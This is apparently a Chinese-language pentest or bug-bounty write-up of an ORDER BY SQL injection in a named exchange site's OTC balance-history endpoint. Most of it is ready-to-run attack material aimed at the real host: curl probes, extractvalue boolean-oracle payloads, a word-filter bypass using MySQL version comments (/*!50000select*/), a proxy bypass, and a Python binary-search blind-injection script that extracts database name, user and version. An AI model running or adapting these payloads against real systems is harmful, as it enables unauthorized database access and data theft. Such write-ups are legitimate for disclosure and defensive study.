# basekx OTC 余额流水 orderBy 参数 ORDER BY 拼接 SQL 注入

## 结论
`GET /otc/balance/historyPage` 的 `orderBy` 参数未经白名单/参数化，被直接拼进后端 MySQL 的 `ORDER BY` 子句。
服务端对 `select` 等整词有过滤，但 MySQL 版本注释 `/*!50000select*/` 可绕过。
用 `extractvalue()` 报错构造出稳定布尔 oracle：**真 = Interval Service Error（54B），假 = success（235B）**。
任意注册用户即可利用，可读 `database()` / `user()` / `version()` 与 `information_schema` 元数据。

## 前置条件
1. 任意可注册/自建账号的有效会话：`Authorization: <JWT>`（裸 JWT，无需 Cookie；同栈也可用 `token` cookie）。
2. 请求头 `version: 3.1.2`（缺省时边缘层常回 403/空体）。
3. `curl --noproxy '*'` 直连。平台记录代理是 Go net/http MITM，会改写/剥离响应与头，布尔差分判据可能被污染成假阴性。
4. 串行 ≥1.4s/发，避免限速。
5. 只读：仅 `SELECT` / `extractvalue`，不堆叠、不写文件。

## 0. 结构探针（先确证参数真的进了 ORDER BY）
```bash
H='https://www.basekx.com'; P='/otc/balance/historyPage'
JWT='<REDACTED>'
for ob in id user_id '(id)' '%60id%60' create_time amount no_such_col; do
  curl -sS --noproxy '*' -o /tmp/r -w "$ob | %{http_code} %{size_download}\n" \
    "$H$P?orderBy=$ob" -H "Authorization: $JWT" -H 'version: 3.1.2'
done
```
- `id` / `user_id` / `(id)` / `` `id` `` → `HTTP 200`，`{"code":0,"msg":"success",...}`
- `create_time` / `amount` / 未知列 → `HTTP 200`，54B，`{"code":-1,"msg":"Interval Service Error","data":null}`

两种行为同时出现才说明：参数不做白名单，而是原样交给数据库做列名/表达式求值。

## 1. 布尔分叉（注入成立的核心判据）
```bash
# 真分支
curl -sS --noproxy '*' "$H$P?orderBy=extractvalue(1,if(1=1,'~','x'))" \
  -H "Authorization: $JWT" -H 'version: 3.1.2' -w ' | %{size_download}B\n'
# → 200 / 54B / {"code":-1,"msg":"Interval Service Error","data":null}

# 假分支
curl -sS --noproxy '*' "$H$P?orderBy=extractvalue(1,if(1=2,'~','x'))" \
  -H "Authorization: $JWT" -H 'version: 3.1.2' -w ' | %{size_download}B\n'
# → 200 / 235B / {"code":0,"msg":"success","data":{"data":[],"pageRequest":{"orderBy":"extractvalue(1,if(1=2,'~','x'))",...}}}
```
注意假分支里 `pageRequest.orderBy` 会把载荷原样回显 —— 这只能证明参数被接收，**必须配真分支的 54B 报错才构成 SQL 求值证据**，只回显不能单独定论。

## 2. 绕过整词过滤
`database()` 直接放在 `if()` 里会被过滤；用版本注释拆词：
```
orderBy=extractvalue(1,if((/*!50000select*/database())='otc','~','x'))
→ 54B Interval Service Error（判真）
```
同理替换为：
```
if((/*!50000select*/user()) like 'iccnewrds@%','~','x')
if((/*!50000select*/version()) like '5.7.44%','~','x')
if((/*!50000select*/count(*))>0,'~','x')
```

## 3. 取值脚本（二分布尔盲注）
```python
import requests, sys, time
H   = "https://www.basekx.com/otc/balance/historyPage"
JWT = "<REDACTED>"
S   = requests.Session(); S.trust_env = False          # 绕系统代理
HDR = {"Authorization": JWT, "version": "3.1.2"}
TRUE_SIG = '"msg":"Interval Service Error"'            # 54B

def q(cond: str) -> bool:
    payload = f"extractvalue(1,if(({cond}),'~','x'))"
    r = S.get(H, params={"orderBy": payload}, headers=HDR, timeout=20)
    time.sleep(1.4)                                    # 串行限速
    return TRUE_SIG in r.text

def read(expr: str, maxlen: int = 64) -> str:
    out = ""
    for i in range(1, maxlen + 1):
        lo, hi = 32, 126
        if not q(f"length(({expr}))>={i}"):        # 到串尾
            break
        while lo < hi:                             # 二分字符
            mid = (lo + hi) // 2
            if q(f"ascii(substr(({expr}),{i},1))>{mid}"):
                lo = mid + 1
            else:
                hi = mid
        out += chr(lo)
    return out

print("database:", read("/*!50000select*/database()"))
print("user    :", read("/*!50000select*/user()"))
print("version :", read("/*!50000select*/version()"))
```

## 4. 判据小结
| 观察 | 含义 |
|---|---|
| 200 / 54B / `Interval Service Error` | 条件为**真**（extractvalue 抛错分支） |
| 200 / 235B / `code:0 success` | 条件为**假** |
| 200 / code:0，`orderBy` 原样回显 | 参数被接收，但**未证明** SQL 求值 |
| 200 / 33B「登录失效」 | JWT 过期，需重新登录 |
| 403 / 空体 | 缺 `version` 头，或流量走了代理/被边缘拦 |

## 5. 失败时的常见原因
1. **两分支响应同长度同语义**：说明该实例的 orderBy 做了白名单/参数化（不是本漏洞），换接口或放弃，不要硬报。
2. **`select` 被整词拦**：加 `/*!50000select*/`、`/*!50000SELECT*/`；也可用 `database()` 无 select 的形态先验证。
3. **响应体被改写 / 头被剥离**：去掉系统代理（`--noproxy '*'` / `trust_env=False`）。
4. **请求被 CDN 缓存**：给 URL 加随机无关参数（如 `&_=<rand>`）或走动态前缀，避免读到他人才缓存。
5. **并发导致差分抖动**：严格串行 ≥1.4s，先各跑两次确认分叉稳定再自动化。

## 6. 边界
自测账号在 otc 库对应表 0 行，行级数据外带（具体流水）受限；元数据（库名/DB 账号/版本/information_schema）读取不受影响。